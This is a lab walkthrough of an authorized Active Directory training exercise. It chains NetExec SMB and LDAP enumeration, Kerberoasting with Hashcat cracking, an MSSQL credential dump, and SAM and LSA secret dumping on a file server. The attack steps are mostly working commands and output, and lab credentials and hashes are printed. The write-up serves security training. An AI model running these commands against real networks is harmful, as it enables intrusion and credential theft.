# HAL – NetExec: Full Walkthrough

**Platform:** Just Hacking Training (JHT)  
**Room / Lab:** HAL – NetExec  
**Module:** Starting Bloodhound → Impersonating an Admin  
**Format:** Hack-Along (HAL) with John Hammond  
**Lab date:** 2026-12-30  
**Attacker:** Kali Linux, VPN IP `10.200.154.2`  
**Domain:** `netexec.lab`

> This is an original walkthrough of an isolated, authorized JHT training lab. All credentials, hashes, and ZIP files in this repository belong to that disposable lab. Do not reuse any of them outside it.

## Lab overview and goal

The lab is a small Active Directory enterprise with a domain controller, a file server, and a SQL server. The goal of the module is to use NetExec and BloodHound to move from an initial domain user to File Server administrative access, impersonate an administrator, and finally obtain a callback and complete the lab.

The full sidebar has **26 entries**. Starting Bloodhound is entry 11, not entry 8. The lab was completed through **Owning FS01**. The lesson 21 username was answered as `johna` from the cached domain credential (`DCC2`) found in FS01 LSA secrets and his confirmed Domain Admins membership. No active domain-controller logon session was available to impersonate at capture time, so entries 22–26 are marked **NOT EXECUTED — BLOCKED** rather than fabricated.

## Environment

| Host | IP | Role | Relevant ports / notes |
|---|---|---|---|
| Kali | `10.200.154.2` | Attacker | VPN address; NetExec, Impacket, Hashcat, BloodHound CE |
| DC01 | `10.1.91.233` | Domain Controller | DNS 53, LDAP 389, SMB 445; SMB signing enabled; null auth allowed |
| FS01 | `10.1.131.22` | File Server | SMB 445; SMB signing disabled; null auth allowed |
| SQL01 | `10.1.175.26` | SQL Server | MSSQL 1433; SQL Server 2016 / MSSQL 2022 RTM 16.0.1000 |
| ADCS01 | `adcs01.netexec.lab` | Enterprise CA host | Named by BloodHound ADCS collection; not part of the initial three-host map |

### Credentials and access

| User | Password | How obtained | Access proved |
|---|---|---|---|
| `johnh` | `plzsubscribe` | Leaked in the SMB user description | Domain user |
| `sqlsvc` | `letme1n` | Kerberoasted TGS-REP for `MSSQLSvc/fs01.netexec.lab:1433`, cracked with Hashcat mode 13100 | MSSQL login on SQL01 |
| `benjaminm` | `w5gzI6&xx%aBqZC^GZ` | Plaintext row in SQL01 `users.dbo.credentials` | Member of `FSAdmins`; local administrator on FS01 (`Pwn3d!`) |
| `johna` | Not recovered (DCC2 cached on FS01) | FS01 LSA secrets; LDAP and BloodHound show membership in `Domain Admins` | Lesson 21 answer; no active interactive session was present for token impersonation |

## Attack chain

```mermaid
flowchart LR
    A["johnh:plzsubscribe<br/>SMB user description"] --> B["SMB shares on FS01<br/>Everyone / Secret"]
    B --> C["BloodHound collection<br/>33 templates, 1 CA"]
    C --> D["Kerberoast sqlsvc<br/>TGS-REP RC4"]
    D --> E["hashcat -m 13100<br/>letme1n"]
    E --> F["MSSQL on SQL01<br/>sqlsvc login"]
    F --> G["users.dbo.credentials<br/>benjaminm plaintext"]
    G --> H["FSAdmins member<br/>local admin on FS01"]
    H --> I["FS01 Pwn3d!<br/>SAM and LSA dumped"]
    I --> J["LSA cached credentials<br/>johna DCC2 on FS01"]
    J --> K["Lesson 21 answer: johna<br/>Domain Admins"]
    K -. "no active session" .-> L["Lessons 22-26<br/>not executed"]
```

## Lesson map

| # | Sidebar lesson | Status | Short result |
|---:|---|---|---|
| 1 | Introduction | Complete | Orientation only |
| 2 | JHT Support | Complete | No lab action |
| 3 | NetExec Overview | Complete | Tool background |
| 4 | Lab Virtual Machines | Complete | Kali, DC01, FS01, SQL01 |
| 5 | VM Control Panel | Complete | Lab start/stop only |
| 6 | Enumerating Hosts | Complete | Three SMB hosts identified |
| 7 | Finding SMB Shares | Complete | `johnh` can read `Everyone` and `Secret`; null share enum is denied |
| 8 | Dumping Share Contents | Complete | `Everyone` empty; `Secret\note.txt` is a decoy note |
| 9 | Finding Users | Complete | 26 users; `johnh` password leaked in description |
| 10 | Validating Credentials | Complete | `johnh:plzsubscribe` valid on DC01 |
| 11 | Starting Bloodhound | Complete | BloodHound CE at `http://localhost:8080` |
| 12 | Setting up DNS (unnecessary) | Skipped | Only DC01 has DNS open; lab DNS already works |
| 13 | Bloodhound Loot via NetExec | Complete | ZIP with 33 certificate templates and one Enterprise CA |
| 14 | Finding Kerberoastable Users | Complete | `sqlsvc` has an SPN; `krbtgt` is skipped |
| 15 | Kerberoasting with NetExec | Complete | RC4 TGS-REP hash for `sqlsvc` |
| 16 | Cracking the Hash | Complete | `sqlsvc:letme1n` |
| 17 | Accessing the Database | Complete | MSSQL login on SQL01 |
| 18 | Dumping Data | Complete | `users.credentials` → `benjaminm` |
| 19 | Revisiting Bloodhound | Complete | `benjaminm` is in `FSAdmins` |
| 20 | Owning FS01 | Complete | `benjaminm` is local admin on FS01; SAM dumped |
| 21 | Impersonating an Admin | **Answer: `johna`** | LSA `DCC2` cache + Domain Admins; live logged-on list showed only `FS01$` |
| 22 | Reverse Shell Payload Setup | **NOT EXECUTED** | No active `johna` token on FS01 |
| 23 | Metasploit Listener Setup | **NOT EXECUTED** | No active `johna` token on FS01 |
| 24 | Hosting Our Payload | **NOT EXECUTED** | No active `johna` token on FS01 |
| 25 | Getting our Callback | **NOT EXECUTED** | No active `johna` token on FS01 |
| 26 | You win! | **NOT EXECUTED** | No callback or final proof captured |

---

## Lesson 1–5 — Introduction, support, overview, VMs, and VM control

These lessons contain no attack command. They introduce the NetExec tool, the JHT support process, and the browser-controlled virtual machines. The hosts used in the rest of this walkthrough are DC01 (`10.1.91.233`), FS01 (`10.1.131.22`), and SQL01 (`10.1.175.26`).

## Lesson 6 — Enumerating Hosts

**Why:** NetExec can identify Windows hosts, hostnames, domains, SMB signing, SMBv1, null-auth support, and whether a host is a domain controller — all without credentials.

```bash
nxc smb 10.1.91.233 10.1.131.22 10.1.175.26
```

Representative output:

```text
SMB  10.1.131.22  445  FS01   [*] Windows 10 / Server 2019 Build 17763 x64 (name:FS01) (domain:netexec.lab) (signing:False) (SMBv1:False) (Null Auth:True)
SMB  10.1.91.233  445  DC01   [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:netexec.lab) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.1.175.26  445  SQL01  [*] Windows Server 2016 Datacenter 14393 (name:SQL01) (domain:netexec.lab) (signing:False) (SMBv1:True)
```

**Findings:** FS01 and SQL01 do not require SMB signing; DC01 does. All three expose SMB, although SQL01 is primarily used through TCP 1433. Full output: [`evidence/01-orientation-and-enumeration/hosts-and-shares.txt`](evidence/01-orientation-and-enumeration/hosts-and-shares.txt).

## Lesson 7 — Finding SMB Shares

**Why:** Null authentication was accepted, but it did not grant share enumeration. Validating with the leaked domain user `johnh` gave a useful share list.

```bash
nxc smb 10.1.91.233 -u '' -p '' --shares
nxc smb 10.1.131.22 -u '' -p '' --shares
nxc smb 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --shares
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --shares
```

Null-auth result on both hosts:

```text
[-] Error enumerating shares: STATUS_ACCESS_DENIED
```

FS01 shares as `johnh`:

```text
Share      Permissions   Type      Remark
ADMIN$                   DISKTREE  Remote Admin
C$                       DISKTREE  Default share
Everyone   READ          DISKTREE  Everyone can access
IPC$       READ          IPC       Remote IPC
Secret     READ,WRITE    DISKTREE  This share stores secrets. No peeking
```

**Finding:** `Everyone` and `Secret` are readable by an ordinary domain user. `Secret` is the obvious next target.

## Lesson 8 — Dumping Share Contents

**Why:** Listing share contents confirms whether the readable shares contain files worth downloading.

```bash
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Everyone --dir
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Secret --dir
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Secret --get-file note.txt /tmp/note.txt
cat /tmp/note.txt
```

Representative output:

```text
Everyone: only . and ..
Secret:   fr--  39  Sun Mar 10 01:54:19 2024  note.txt
[+] File 'note.txt' was downloaded to '/tmp/note.txt'
```

`note.txt` contains:

```text
Remember to unmount the secret share!
```

**Conclusion:** This was a dead end and likely a hint to clean up after mounting the share. It did not contain credentials. Evidence: [`share-contents.txt`](evidence/01-orientation-and-enumeration/share-contents.txt) and [`secret-note.txt`](evidence/01-orientation-and-enumeration/secret-note.txt).

## Lesson 9 — Finding Users

**Why:** Anonymous SMB user enumeration can expose account descriptions and password policy. No lockout threshold means cautious validation will not lock out accounts, but brute force was still unnecessary.

```bash
nxc smb 10.1.91.233 -u '' -p '' --users
nxc smb 10.1.91.233 -u '' -p '' --pass-pol
```

Representative output:

```text
johna      2024-03-08 00:23:36  0  John Admin
johnh      2024-03-09 01:52:35  0  John Hammond (Password : plzsubscribe)
...
sqlsvc     2024-03-09 05:14:05  0
[*] Enumerated 26 local users: NETEXEC

Minimum password length: None
Password Complexity Flags: 000000
Account Lockout Threshold: None
```

**Finding:** The `johnh` description leaks the plaintext password `plzsubscribe`. `johna` is described as “John Admin” and later confirmed as a Domain Admin. Evidence: [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt).

## Lesson 10 — Validating Credentials

**Why:** Always test a discovered credential against the relevant service and distinguish valid credentials from command execution rights.

```bash
nxc smb 10.1.91.233 -u 'johnh' -p 'plzsubscribe'
```

Output:

```text
[+] netexec.lab\johnh:plzsubscribe
```

There is no `(Pwn3d!)` marker, so `johnh` is a valid domain user but not a local administrator on DC01. Evidence: [`users-policy-shares.txt`](evidence/01-orientation-and-enumeration/users-policy-shares.txt).

## Lesson 11 — Starting BloodHound

BloodHound Community Edition is pre-running at `http://localhost:8080`. The walkthrough login is `bloodhound-admin` / `bloodhound-password`. Before importing loot the interface has no data.

I treated “No Data Available” as expected, not as an error. The existing browser profile already contained the authenticated BloodHound session; a fresh automated login attempt returned “Login failed” and was not needed for the collection. No BloodHound UI screenshot is included because the final automated capture did not authenticate successfully; the exported ZIP was analyzed directly instead.

## Lesson 12 — Setting up DNS (unnecessary)

**Why this was skipped:** The lab VMs already resolve `netexec.lab`. Editing `/etc/resolv.conf` on the provided Kali VM breaks name resolution. DNS reachability was checked instead:

```bash
nmap -Pn -p 53 10.1.91.233 10.1.131.22 10.1.175.26 --open
```

Only DC01 (`10.1.91.233`) has TCP 53 open. NetExec’s BloodHound collection was therefore pointed at DC01 with `--dns-server 10.1.91.233`.

## Lesson 13 — Bloodhound Loot via NetExec

**Why:** NetExec can collect users, groups, ACLs, trusts, sessions, local-admin relationships, and ADCS information and package it as a BloodHound-compatible ZIP.

```bash
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --bloodhound --collection All --dns-server 10.1.91.233
```

Representative output:

```text
LDAP  10.1.91.233  389  DC01  Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts
LDAP  10.1.91.233  389  DC01  Bloodhound data collection completed in 1M 2S
LDAP  10.1.91.233  389  DC01  Collecting ADCS data (CertiHound)...
LDAP  10.1.91.233  389  DC01  Found 33 certificate templates
LDAP  10.1.91.233  389  DC01  Found 1 Enterprise CAs
LDAP  10.1.91.233  389  DC01  Compressing output into /home/shrdx/.nxc/logs/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip
```

The recaptured ZIP is committed at [`evidence/02-bloodhound/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip`](evidence/02-bloodhound/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip). Evidence: [`bloodhound-collection.txt`](evidence/02-bloodhound/bloodhound-collection.txt).

## Lesson 14 — Finding Kerberoastable Users

**Why:** An account with a service principal name can have a TGS-REP requested by any domain user. That ticket is encrypted with the service account’s password-derived key and can be cracked offline.

The BloodHound ZIP data shows:

```text
SQLSVC@NETEXEC.LAB  SPN: MSSQLSvc/fs01.netexec.lab:1433
KRBTGT@NETEXEC.LAB  SPN: kadmin/changepw  (disabled built-in account)
```

**Lesson answer:** `sqlsvc` is the Kerberoastable user. The SPN references `fs01.netexec.lab`, but the password was accepted by SQL01 at `10.1.175.26`. That is a lab configuration detail; do not assume the hostname suffix and IP belong to the same VM.

## Lesson 15 — Kerberoasting with NetExec

**Why:** NetExec can request the TGS-REP and print the hash in Hashcat mode 13100 format (`$krb5tgs$23$`, RC4).

```bash
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --kerberoasting ./kerberoastable.txt
```

Representative output:

```text
[*] Skipping disabled account: krbtgt
[*] Total of records returned 1
[*] sAMAccountName: sqlsvc, memberOf: [], pwdLastSet: 2024-03-09 10:44:05.064368, lastLogon: 2024-03-09 10:48:13.041804
$krb5tgs$23$*sqlsvc$NETEXEC.LAB$netexec.lab\sqlsvc*$13f57b1512b85baa...
```

**Lesson answer:** the Kerberoastable user is `sqlsvc`. The hash is very long and is truncated above for readability; the full captured hash is in [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt) and [`evidence/artifacts/kerberoastable.txt`](evidence/artifacts/kerberoastable.txt).

## Lesson 16 — Cracking the Hash

**Why:** Hashcat mode `13100` is Kerberos 5 TGS-REP etype 23 (RC4-HMAC). Because the service account uses a weak password, a standard wordlist cracks it immediately.

```bash
hashcat -m 13100 --potfile-disable --quiet evidence/03-kerberoasting-and-mssql/kerberoastable.txt /usr/share/wordlists/rockyou.txt
```

Representative final line (hash shortened here):

```text
$krb5tgs$23$*sqlsvc$NETEXEC.LAB$netexec.lab\sqlsvc*$13f57b1512b85baa...:letme1n
```

**Lesson answer:** `letme1n`.

The lesson’s John command was:

```bash
john --format=krb5tgs --wordlist=/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt kerberoastable.txt
```

It produces the same plaintext. The first recorded hashcat run from the learner’s session completed in roughly three seconds; the recaptured `--quiet` run does not print timing, so the timing claim comes from the original session notes. Evidence: [`kerberoast-and-crack.txt`](evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt).

## Lesson 17 — Accessing the Database

**Why:** Kerberoasting gave SQL service credentials. NetExec can validate them against MSSQL; Impacket gives an interactive SQL shell.

```bash
nxc mssql 10.1.175.26 -u 'sqlsvc' -p 'letme1n'
impacket-mssqlclient netexec.lab/sqlsvc:letme1n@10.1.175.26 -windows-auth
```

Representative output:

```text
MSSQL  10.1.175.26  1433  SQL01  [*] Windows Server 2016 Build 14393 (2022 RTM 16.0.1000) (name:SQL01) (domain:netexec.lab)
MSSQL  10.1.175.26  1433  SQL01  [+] netexec.lab\sqlsvc:letme1n

Impacket v0.13.1
SQL (netexec\sqlsvc  guest@master)>
```

**Note:** `10.1.175.26` is SQL01. `10.1.131.22` is FS01 and does not expose MSSQL.

## Lesson 18 — Dumping Data

**Why:** The SQL login may be able to read application databases. `enum_db` lists databases; the non-default database is where application data lives.

```text
enum_db
use users
SELECT name FROM sys.tables;
SELECT * FROM credentials;
```

Representative output:

```text
name     is_trustworthy_on
master           0
tempdb           0
model            0
msdb             1
users            0

name
-----------
credentials

username     password
------------ ---------------------
b'benjaminm' b'w5gzI6&xx%aBqZC^GZ'
```

**Lesson answers:** the non-default interesting database is `users`; its table is `credentials`. The row gives `benjaminm:w5gzI6&xx%aBqZC^GZ`. Evidence: [`mssql.txt`](evidence/03-kerberoasting-and-mssql/mssql.txt).

## Lesson 19 — Revisiting Bloodhound

**Why:** The new credential should be checked for group membership and administrative relationships, both in BloodHound and directly over LDAP.

```bash
nxc ldap 10.1.91.233 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --query '(sAMAccountName=benjaminm)' 'memberOf'
nxc ldap 10.1.91.233 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --query '(sAMAccountName=johna)' 'memberOf'
```

Output:

```text
[+] Response for object: CN=Benjamin Miller,CN=Users,DC=netexec,DC=lab
memberOf  CN=FSAdmins,CN=Users,DC=netexec,DC=lab

[+] Response for object: CN=John Admin,CN=Users,DC=netexec,DC=lab
memberOf  CN=Domain Admins,CN=Users,DC=netexec,DC=lab
```

**Lesson answer:** `benjaminm` belongs to the domain group `FSAdmins`. Evidence: [`ldap-memberships.txt`](evidence/04-fs01/ldap-memberships.txt).

## Lesson 20 — Owning FS01

**Why:** `FSAdmins` is a member of FS01’s local `Administrators` group. Membership in that domain group therefore makes `benjaminm` a local administrator on FS01, allowing remote command execution and local secret dumping.

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --shares
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -X 'net localgroup Administrators'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --sam
```

Representative output:

```text
[+] netexec.lab\benjaminm:w5gzI6&xx%aBqZC^GZ (Pwn3d!)

Members
Administrator
NETEXEC\Domain Admins
NETEXEC\FSAdmins

NETEXEC\FS01$  logon_server:

Administrator:500:aad3b435b51404eeaad3b435b51404ee:b90ce5baaba57c28a7b91c88f1adcb98:::
Guest:501:...
DefaultAccount:503:...
WDAGUtilityAccount:504:...
[+] Added 4 SAM hashes to the database
```

**Finding:** `benjaminm` owns FS01. The local SAM hashes were not immediately useful; the `Administrator` hash belongs to the local account and was not reused to obtain a domain-controller shell.

Evidence: [`fs01-foothold.txt`](evidence/04-fs01/fs01-foothold.txt).

## Lesson 21 — Impersonating an Admin

**Why:** NetExec’s `--loggedon-users` uses the Workstation Service to list interactive users and their logon server. If a domain administrator is logged on from DC01, NetExec can impersonate that token with `--impersonate` and run a command in the administrator’s context.

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --qwinsta
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -X 'query user'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --lsa
```

Actual live-session output:

```text
NETEXEC\FS01$  logon_server:
```

`--qwinsta` showed only `Services` and an empty `Console` session; `query user` returned `No User exists for *`. BloodHound’s session results were also empty for FS01. Because no active admin session was visible, the LSA dump was checked for cached domain logons.

```text
[+] Dumped 9 LSA secrets to /home/shrdx/.nxc/logs/lsa/FS01_10.1.131.22_2026-12-30_113929.secrets

NETEXEC.LAB /labadmin:$DCC2$10240#labadmin#d48178337b760cd720d5a62934d32523: (2024-03-08 20:33:21.996608+00:00)
NETEXEC.LAB /benjaminm:$DCC2$10240#benjaminm#a19b8a05e72292b2db351f598e98368e: (2024-03-09 19:49:23.782948+00:00)
NETEXEC.LAB /johna:$DCC2$10240#johna#8df9f42b0ce2eacd685096b7d220c712: (2024-03-22 01:34:22.303746+00:00)
```

The `johna` DCC2 entry proves a cached domain logon for `johna` on FS01. Combined with the LDAP and BloodHound evidence that `johna` is a `Domain Admins` member and the SMB description “John Admin,” this identifies the domain-controller administrator user asked about in the lesson.

### Lesson question

> What is the username of the logged in user from the domain controller?

**Lesson answer:** `johna`.

**Evidence provenance:** FS01 LSA secrets contain `johna`’s cached domain credential (`DCC2`); LDAP and BloodHound both put `johna` in `Domain Admins`; SMB user enumeration describes him as “John Admin.”

**Caveat:** `--loggedon-users` itself returned only `NETEXEC\FS01$` at capture time, so there was no active interactive token to pass to `--impersonate`. The DCC2 hash was tested against the 10k common-password list and the first 200,000 `rockyou.txt` entries without a hit; no plaintext password was recovered. Evidence: [`loggedon-and-qwinsta.txt`](evidence/05-impersonation/loggedon-and-qwinsta.txt), [`lsa-dpapi.txt`](evidence/05-impersonation/lsa-dpapi.txt), and [`johna-dcc2-crack.txt`](evidence/05-impersonation/johna-dcc2-crack.txt).

## Lessons 22–26 — Payload, listener, hosting, callback, win

**Status: NOT EXECUTED — BLOCKED.**

These lessons depend on an active lesson 21 impersonation context: the callback is supposed to run through the impersonated administrator token. Because no `DC01` logon session was present on FS01, there was no administrator token to impersonate. Generating a payload, starting a listener, or hosting a file without that context would not reproduce the lesson or prove the chain.

The intended continuation, once `johna` appears in `--loggedon-users`, is:

1. Generate a Windows reverse-shell payload pointing at the Kali VPN IP.
2. Start a Metasploit multi/handler on the same IP and port.
3. Host the payload from a temporary HTTP server on Kali.
4. Download and execute it on FS01 using NetExec’s `--impersonate johna` command execution.
5. Capture the callback, run `whoami` and `hostname` for proof, and remove the uploaded payload if safe.

No command or output for steps 1–5 is claimed here because none was executed during this verification run.

---

## BloodHound analysis

### Owned principals

The imported ZIP does not set BloodHound’s `owned` property for the accounts. For this walkthrough, the manually tracked principals are:

- `johnh@NETEXEC.LAB` — initial domain user, no local admin edge.
- `sqlsvc@NETEXEC.LAB` — Kerberoastable service account, cracked password.
- `benjaminm@NETEXEC.LAB` — `FSAdmins` member and FS01 local administrator.

### Domain Admins

Direct membership from `groups.json`:

| Group | Members |
|---|---|
| `DOMAIN ADMINS@NETEXEC.LAB` | `JOHNA@NETEXEC.LAB`, `ADMINISTRATOR@NETEXEC.LAB` |
| `FSADMINS@NETEXEC.LAB` | `BENJAMINM@NETEXEC.LAB` |

### Kerberoastable users

- `SQLSVC@NETEXEC.LAB` — `MSSQLSvc/fs01.netexec.lab:1433`.
- `KRBTGT@NETEXEC.LAB` — `kadmin/changepw`; disabled built-in account and not a usable target.

### FSAdmins → FS01

The graph data does not contain `LocalAdmins` results, but the live FS01 command `net localgroup Administrators` lists both `NETEXEC\Domain Admins` and `NETEXEC\FSAdmins`. Therefore the verified chain is:

```text
benjaminm → member of FSAdmins → member of FS01 local Administrators → Pwn3d! on FS01
```

### Sessions and local-admin edges

- FS01 sessions: collected, zero results.
- SQL01 sessions: collected, zero results.
- DC01 sessions: collected, zero results.
- LocalAdmins collections are absent/null in the exported JSON, so no BloodHound `AdminTo` edges can be cited from this ZIP.
- Live `--loggedon-users` and `--qwinsta` on FS01 showed no active `johna` session.
- FS01 LSA secrets independently contained cached DCC2 credentials for `labadmin`, `benjaminm`, and `johna`, confirming that `johna` had a cached domain logon on FS01.

### Shortest path implication

BloodHound’s graph does not contain the live session or local-admin edges needed for a complete shortest-path query, but the verified manual chain is:

```text
johnh -> bloodhound loot -> sqlsvc TGS-REP -> letme1n -> SQL01 users.credentials
      -> benjaminm -> FSAdmins -> FS01 local Administrators -> Pwn3d! -> FS01 LSA secrets
      -> johna DCC2 + Domain Admins membership -> lesson 21 answer: johna
```

The remaining step — executing code as `johna` through token impersonation and receiving a callback — was not achieved because no active interactive `johna` session appeared during capture.

### ADCS / ESC review

The collection found **33 certificate templates** and **one Enterprise CA**:

```text
NETEXEC-ADCS01-CA@NETEXEC.LAB
DNS host: adcs01.netexec.lab
Flags: 10
```

No ESC path is confirmed from this ZIP. Several templates set `EnrolleeSuppliesSubject` (for example `OfflineRouter`, `CA`, `SubCA`, and `CrossCA`), but that flag alone is not proof of ESC1: a low-privileged user must also be able to enroll, manager approval must not block issuance, and the template must permit a useful authentication EKU. Those enrollment ACLs were not validated with Certipy during this run.

**Next ADCS check:**

```bash
certipy find -u 'johnh' -p 'plzsubscribe' -dc-ip 10.1.91.233 -vulnerable -stdout
```

If Certipy is unavailable, mark ESC1–ESC8 as unverified. Do not report the template count itself as a vulnerability.

## Screenshots

- [`01-original-live-session.png`](assets/screenshots/01-original-live-session.png) — native desktop capture of the live terminal during FS01 enumeration.
- [`02-original-live-session-secret-share.png`](assets/screenshots/02-original-live-session-secret-share.png) — native desktop capture of the terminal after the session check.
- [`02-kerberoast-and-crack-rendered.png`](assets/screenshots/02-kerberoast-and-crack-rendered.png) — rendered from the saved transcript, not a native desktop capture.
- [`03-fs01-foothold-rendered.png`](assets/screenshots/03-fs01-foothold-rendered.png) — rendered from the saved FS01 transcript.
- [`04-mssql-dump-rendered.png`](assets/screenshots/04-mssql-dump-rendered.png) — rendered from the saved MSSQL transcript.
- [`05-impersonation-check-rendered.png`](assets/screenshots/05-impersonation-check-rendered.png) — rendered from the saved session-check transcript.

The rendered images are included for readability and are explicitly labelled; they are not presented as original screen captures.

## Troubleshooting

### NetExec schema mismatch

If NetExec reports a database schema mismatch for SMB or MSSQL, back up and remove only that workspace database, then rerun NetExec to recreate it:

```bash
cp ~/.nxc/workspaces/default/smb.db ~/nxc_smb.bak
rm -f ~/.nxc/workspaces/default/smb.db
cp ~/.nxc/workspaces/default/mssql.db ~/nxc_mssql.bak
rm -f ~/.nxc/workspaces/default/mssql.db
```

### zsh and angle brackets

zsh treats unquoted `<` and `>` as redirection. Never paste placeholder syntax such as angle-bracketed usernames into a zsh command. Use literal values and single-quote passwords.

### Passwords containing shell metacharacters

`benjaminm`’s password contains `&`, `%`, and `^`. Single quotes prevent shell interpretation:

```bash
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ'
```

### SQL01 versus FS01

- `10.1.175.26` = SQL01 = TCP 1433.
- `10.1.131.22` = FS01 = SMB only.

The `sqlsvc` SPN says `MSSQLSvc/fs01.netexec.lab:1433`, but the working MSSQL endpoint in this lab is SQL01 at `10.1.175.26`.

### Untrusted domain error

If a lab VM reports “The login is from an untrusted domain,” restart the lab VMs from the JHT control panel and wait for Active Directory services to settle before retrying.

## Next steps

1. Recheck FS01 with `--loggedon-users` and `--qwinsta` until `johna` appears with `logon_server: DC01`.
2. If the session appears, run a harmless proof command through `--impersonate johna`, such as `whoami`.
3. Continue lessons 22–26 with the reverse-shell payload, Metasploit handler, HTTP hosting, and callback.
4. Remove the uploaded payload after capturing proof.
5. Independently validate ADCS with Certipy and update the ESC section with real results.
6. Optionally crack the `johna` DCC2 hash offline with a larger wordlist or rules; this was not completed here.

## Evidence index

| Path | Content |
|---|---|
| `evidence/01-orientation-and-enumeration/hosts-and-shares.txt` | Host discovery and denied null share enumeration |
| `evidence/01-orientation-and-enumeration/users-policy-shares.txt` | Users, password policy, `johnh` validation, FS01 share list |
| `evidence/01-orientation-and-enumeration/share-contents.txt` | `Everyone` and `Secret` directory listings |
| `evidence/01-orientation-and-enumeration/secret-note.txt` | Download and contents of `note.txt` |
| `evidence/02-bloodhound/bloodhound-collection.txt` | NetExec BloodHound collection |
| `evidence/02-bloodhound/DC01_10.1.91.233_2026-12-30_112716_bloodhound.zip` | BloodHound JSON export |
| `evidence/03-kerberoasting-and-mssql/kerberoast-and-crack.txt` | Kerberoast request and Hashcat crack |
| `evidence/03-kerberoasting-and-mssql/mssql.txt` | MSSQL validation and database dump |
| `evidence/04-fs01/fs01-foothold.txt` | FS01 admin proof, local group, logged-on users, SAM |
| `evidence/04-fs01/ldap-memberships.txt` | `benjaminm` and `johna` group membership |
| `evidence/05-impersonation/loggedon-and-qwinsta.txt` | Session checks |
| `evidence/05-impersonation/lsa-dpapi.txt` | LSA secrets and DPAPI alternative checks |
| `evidence/05-impersonation/johna-dcc2-crack.txt` | Unsuccessful quick DCC2 crack attempt |
